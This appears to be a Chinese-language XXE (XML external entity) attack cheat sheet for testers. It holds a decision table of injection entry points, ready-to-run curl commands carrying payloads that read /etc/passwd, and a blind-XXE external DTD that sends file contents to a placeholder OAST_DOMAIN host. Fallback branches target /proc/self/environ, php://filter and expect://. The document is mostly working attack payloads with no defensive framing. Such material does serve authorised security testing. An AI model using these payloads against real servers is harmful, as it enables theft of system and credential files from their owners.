## 决策表

| 入口 | 判据 | 下一步 |
| --- | --- | --- |
| `application/xml` / `text/xml` | 解析错误/回显变化 | 基础实体读取 |
| SOAP（`/ws/`、`/soap/`、`?wsdl`） | Envelope 被解析 | 实体放进 body 可回显处 |
| 文件上传 DOCX/XLSX/SVG | 内容被解析 | 改 XML 部件或 SVG 实体 |
| JSON 接口 | 改 `Content-Type: application/xml` 仍接受 | 隐式 XXE |
| 参数像 XML 字符串 | 报错含解析器名 | 直接注入 DOCTYPE |

## 最小可执行串

```bash
# 基础文件读取
curl -sS -X POST 'TARGET/ENDPOINT' -H 'Content-Type: application/xml' --data-binary @- <<'XML'
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root><data>&xxe;</data></root>
XML

# 盲 XXE：外部 DTD + OAST
curl -sS -X POST 'TARGET/ENDPOINT' -H 'Content-Type: application/xml' --data-binary @- <<'XML'
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY % dtd SYSTEM "http://OAST_DOMAIN/e.dtd"> %dtd;]>
<root><data>&send;</data></root>
XML
```

外部 DTD（放 OAST 上）：

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % all "<!ENTITY send SYSTEM 'http://OAST_DOMAIN/?d=%file;'>">
%all;
```

## 判据

- `hit`：响应里出现文件内容；或 OAST 收到带内容的回连
- 盲 XXE：先证明外部 DTD 被拉取（OAST 收到 `.dtd` 请求），再证明内容被带出
- 假点：XML 解析器禁用了外部实体（返回正常但无回显/无回连）
- 只报解析错误不算；记录解析器与错误原文

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| 实体被转义/忽略 | 换入口：文件上传、SOAP、JSON→XML |
| 外部 DTD 拉不到 | 检查出网；改用参数实体 + 本地 DTD |
| 有回显但读不到文件 | 换协议/路径，试 `/proc/self/environ`、应用配置 |
| PHP 环境 | 试 `php://filter`、`expect://`（若启用） |
